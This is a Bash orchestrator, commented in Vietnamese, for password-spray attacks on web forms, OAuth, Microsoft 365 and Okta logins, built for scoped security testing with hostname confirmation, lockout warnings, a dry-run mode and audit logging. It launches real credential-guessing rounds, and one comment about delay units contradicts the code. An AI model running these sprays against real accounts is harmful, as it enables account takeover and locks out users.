#!/bin/bash
# =============================================================================
# Điều phối password spray với bước xác nhận target và cảnh báo khóa tài khoản bắt buộc theo thiết kế.
#
# Các mode:
# http-form: POST username/password tới form HTTP.
# oauth: luồng OAuth password grant, gửi POST với grant_type=password.
# o365: kiểm thử Microsoft 365/Azure AD bằng TREVORspray.
# okta: kiểm thử đăng nhập một lần Okta SSO bằng TREVORspray.
#
# Mỗi vòng dùng một mật khẩu với mọi user, không thử hết mật khẩu liên tục cho từng user.
# Mỗi tài khoản có tối đa một lần sai trong một vòng,
# nhưng không bảo đảm tránh lockout vì ngưỡng/cửa sổ thực tế tùy hệ thống.
#
# Các cổng bắt buộc:
# Nhắc scope/quyền và yêu cầu nhập lại hostname để giảm nhầm target.
# Cảnh báo lockout và câu xác nhận yes theo cấu hình.
# Ghi các lần thử vào JSONL audit.
# Mặc định cách vòng 1.800 giây và jitter 60 giây; --aggressive dùng 60/10 theo nguồn.
#
# Cách dùng:
# tools/spray_orchestrator.sh <target-url> --mode http-form
# Thêm --users users.txt --passes ranked.txt theo CLI.
# Ví dụ mode o365 với https://login.microsoftonline.com
# cùng --users users.txt --passes ranked.txt, chỉ trong phạm vi đã được cấp quyền.
# =============================================================================

set -euo pipefail

TARGET_URL=""
MODE=""
USERS_FILE=""
PASSES_FILE=""
DELAY=1800
JITTER=60
AGGRESSIVE=false
DRY_RUN=false
CONTINUE_ON_HIT=false
I_UNDERSTAND=false

# Tham số riêng cho form HTTP.
POST_DATA=""
CSRF_EXTRACT=""
SUCCESS_REGEX=""
FAIL_REGEX=""

# Tham số riêng cho OAuth.
OAUTH_TOKEN_URL=""
OAUTH_CLIENT_ID=""
OAUTH_CLIENT_SECRET=""
OAUTH_SCOPE=""

while [[ $# -gt 0 ]]; do
    case "$1" in
        --mode)            MODE="$2"; shift 2 ;;
        --users)           USERS_FILE="$2"; shift 2 ;;
        --passes)          PASSES_FILE="$2"; shift 2 ;;
        --delay)           DELAY="$2"; shift 2 ;;
        --jitter)          JITTER="$2"; shift 2 ;;
        --aggressive)      AGGRESSIVE=true; DELAY=60; JITTER=10; shift ;;
        --dry-run)         DRY_RUN=true; shift ;;
        --continue-on-hit) CONTINUE_ON_HIT=true; shift ;;
        --i-understand)    I_UNDERSTAND=true; shift ;;
        --post-data)       POST_DATA="$2"; shift 2 ;;
        --csrf-extract)    CSRF_EXTRACT="$2"; shift 2 ;;
        --success-regex)   SUCCESS_REGEX="$2"; shift 2 ;;
        --fail-regex)      FAIL_REGEX="$2"; shift 2 ;;
        --oauth-client-id)     OAUTH_CLIENT_ID="$2"; shift 2 ;;
        --oauth-client-secret) OAUTH_CLIENT_SECRET="$2"; shift 2 ;;
        --oauth-scope)         OAUTH_SCOPE="$2"; shift 2 ;;
        -h|--help) sed -n '2,30p' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        -*) echo "Unknown flag: $1" >&2; exit 1 ;;
        *) [ -z "$TARGET_URL" ] && TARGET_URL="$1" || { echo "Unexpected arg: $1" >&2; exit 1; }; shift ;;
    esac
done

GREEN='\033[0;32m'; RED='\033[0;31m'; YELLOW='\033[1;33m'; BOLD='\033[1m'; NC='\033[0m'
log_ok()   { echo -e "${GREEN}[+]${NC} $1"; }
log_warn() { echo -e "${YELLOW}[!]${NC} $1"; }
log_err()  { echo -e "${RED}[-]${NC} $1"; }
log_bold() { echo -e "${BOLD}$1${NC}"; }

# Kiểm tra cấu hình.
[ -z "$TARGET_URL" ]  && { log_err "Target URL required"; exit 1; }
[ -z "$MODE" ]        && { log_err "--mode required: http-form|oauth|o365|okta"; exit 1; }
[ -z "$USERS_FILE" ]  && { log_err "--users <file> required"; exit 1; }
[ -z "$PASSES_FILE" ] && { log_err "--passes <file> required"; exit 1; }
[ -f "$USERS_FILE" ]  || { log_err "Users file not found: $USERS_FILE"; exit 1; }
[ -f "$PASSES_FILE" ] || { log_err "Passes file not found: $PASSES_FILE"; exit 1; }

case "$MODE" in
    http-form|oauth|o365|okta) ;;
    *) log_err "Invalid mode: $MODE (use: http-form|oauth|o365|okta)"; exit 1 ;;
esac

# Tách hostname target.
TARGET_HOST="$(echo "$TARGET_URL" | sed -E 's|^https?://([^/:]+).*|\1|')"

# Đếm dữ liệu đầu vào.
USER_COUNT=$(grep -c . "$USERS_FILE" || true)
PASS_COUNT=$(grep -c . "$PASSES_FILE" || true)
TOTAL_ATTEMPTS=$((USER_COUNT * PASS_COUNT))
ROUNDS=$PASS_COUNT
DURATION_SEC=$((ROUNDS * (DELAY + JITTER / 2)))
DURATION_HOURS=$((DURATION_SEC / 3600))
DURATION_DAYS=$((DURATION_HOURS / 24))

# Kiểm tra trước khi chạy.
echo ""
echo "============================================="
log_bold "  SPRAY PRE-FLIGHT — $TARGET_HOST"
echo "============================================="
printf "  %-18s %s\n" "Target URL:"  "$TARGET_URL"
printf "  %-18s %s\n" "Mode:"        "$MODE"
printf "  %-18s %s (%d entries)\n" "Users file:"  "$USERS_FILE"  "$USER_COUNT"
printf "  %-18s %s (%d entries)\n" "Passes file:" "$PASSES_FILE" "$PASS_COUNT"
printf "  %-18s %d (= users × passes)\n" "Total attempts:" "$TOTAL_ATTEMPTS"
printf "  %-18s %d (= pass count)\n" "Rounds:" "$ROUNDS"
printf "  %-18s %ds + %ds jitter %s\n" "Delay/round:" "$DELAY" "$JITTER" \
    "$([ "$AGGRESSIVE" = true ] && echo "(--aggressive)" || echo "")"
printf "  %-18s ~%dh (%dd)\n" "Est. duration:" "$DURATION_HOURS" "$DURATION_DAYS"
printf "  %-18s %s\n" "Dry-run:" "$DRY_RUN"
echo "============================================="

# Cổng 1: nhắc quyền/phạm vi và yêu cầu người dùng nhập lại hostname.
# scope_checker.py là thư viện, không phải CLI tự thực thi policy ở đây,
# nên cơ chế trong nhánh này là người dùng xác nhận đúng đích.
echo ""
log_warn "${BOLD}LEGAL / SCOPE REMINDER${NC}"
log_warn "Credential spray requires EXPLICIT program permission. Most BBPs"
log_warn "list it under prohibited testing. Verify NOW, before continuing:"
log_warn "  - Run /scope $TARGET_HOST to confirm host is in scope"
log_warn "  - Read the program policy for 'credential stuffing', 'brute force',"
log_warn "    'authentication testing' — these are usually explicitly excluded"
log_warn "  - If unsure, ABORT and ask the program first"

# Xác nhận hostname là lớp quan trọng để tránh nhầm
# và luôn áp dụng với lượt thật sự gửi lưu lượng.
# --i-understand chỉ có thể bỏ câu yes về lockout bên dưới,
# không bỏ nhập hostname. Chỉ --dry-run không gửi gì
# mới được bỏ bước hostname.
if [ "$DRY_RUN" != true ]; then
    # Yêu cầu TTY tương tác: con người phải gõ, không nhận qua pipe
    # hoặc agent cấp stdin để tránh cách ghép --i-understand
    # với echo hostname nhằm vượt cổng này.
    if [ ! -t 0 ]; then
        log_err "Refusing to spray: hostname confirmation requires an interactive terminal."
        log_err "This guard cannot be satisfied by piped or automated input. Aborting."
        exit 2
    fi
    echo ""
    read -r -p "Type the target hostname ($TARGET_HOST) to confirm: " TYPED
    if [ "$TYPED" != "$TARGET_HOST" ]; then
        log_err "Hostname confirmation failed (typed '$TYPED', expected '$TARGET_HOST')"
        log_err "Aborting — this guard exists to prevent spraying the wrong target."
        exit 2
    fi
    log_ok "Target confirmed: $TARGET_HOST"
fi

# Cổng 2: cảnh báo lockout và xác nhận.
echo ""
log_warn "${BOLD}LOCKOUT WARNING${NC}"
log_warn "Most lockout policies trigger at 5–10 failed attempts."
log_warn "  Per-user failed attempts (this run):  $ROUNDS"
if [ "$ROUNDS" -gt 5 ]; then
    LOCKOUT_PCT=$((ROUNDS > 10 ? 80 : ROUNDS * 10))
    log_warn "  Estimated accounts likely to be locked: ~${LOCKOUT_PCT}% of $USER_COUNT = $((USER_COUNT * LOCKOUT_PCT / 100))"
else
    log_warn "  Estimated lockout impact: LOW (rounds < typical threshold)"
fi
log_warn "Locked accounts may alert defenders and damage the program relationship."

if [ "$DRY_RUN" = true ]; then
    log_ok "Dry-run mode: would dispatch to '$MODE' handler but skipping execution"
    exit 0
fi

if [ "$I_UNDERSTAND" != true ]; then
    echo ""
    read -r -p "Type 'yes' to proceed (anything else aborts): " CONFIRM
    if [ "$CONFIRM" != "yes" ]; then
        log_warn "Aborted by user"
        exit 0
    fi
fi

# Chuẩn bị audit log.
AUDIT_DIR="recon/${TARGET_HOST}/spray"
mkdir -p "$AUDIT_DIR"
AUDIT_LOG="$AUDIT_DIR/attempts-$(date +%Y%m%dT%H%M%S).jsonl"
export AUDIT_LOG
log_ok "Audit log: $AUDIT_LOG"

# Môi trường chung cho tiến trình con.
export SPRAY_DELAY="$DELAY"
export SPRAY_JITTER="$JITTER"
export SPRAY_CONTINUE_ON_HIT="$CONTINUE_ON_HIT"
export SPRAY_TARGET_URL="$TARGET_URL"
export SPRAY_USERS_FILE="$USERS_FILE"
export SPRAY_PASSES_FILE="$PASSES_FILE"

# Chọn worker theo mode.
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
echo ""
log_ok "Dispatching to '$MODE' handler"
echo ""

case "$MODE" in
    http-form)
        export SPRAY_POST_DATA="$POST_DATA"
        export SPRAY_CSRF_EXTRACT="$CSRF_EXTRACT"
        export SPRAY_SUCCESS_REGEX="$SUCCESS_REGEX"
        export SPRAY_FAIL_REGEX="$FAIL_REGEX"
        python3 "$SCRIPT_DIR/_spray_http_form.py"
        ;;
    oauth)
        export SPRAY_OAUTH_CLIENT_ID="$OAUTH_CLIENT_ID"
        export SPRAY_OAUTH_CLIENT_SECRET="$OAUTH_CLIENT_SECRET"
        export SPRAY_OAUTH_SCOPE="$OAUTH_SCOPE"
        python3 "$SCRIPT_DIR/_spray_oauth.py"
        ;;
    o365|okta)
        if ! command -v trevorspray &>/dev/null; then
            log_err "trevorspray not installed. Run: ./install_tools.sh --with-credential-attack"
            exit 1
        fi
        log_warn "Dispatching to TREVORspray (its own rate-limit/SSH-proxy machinery)"
        log_warn "Per-attempt audit log uses TREVOR output parsing — less granular than http-form mode"
        # Theo nguồn, các module TREVOR có thể hiểu --delay theo phút hoặc giây;
        # mã này truyền giá trị giây, cần đối chiếu phiên bản/module thực tế trước khi dùng.
        trevorspray --users "$USERS_FILE" --passlist "$PASSES_FILE" \
            --url "$TARGET_URL" \
            --delay "$((DELAY / 60))" \
            --jitter "$JITTER" \
            $([ "$CONTINUE_ON_HIT" = true ] || echo "--no-loot")  \
            2>&1 | tee -a "$AUDIT_LOG"
        ;;
esac

echo ""
log_ok "Spray run complete. Audit log: $AUDIT_LOG"
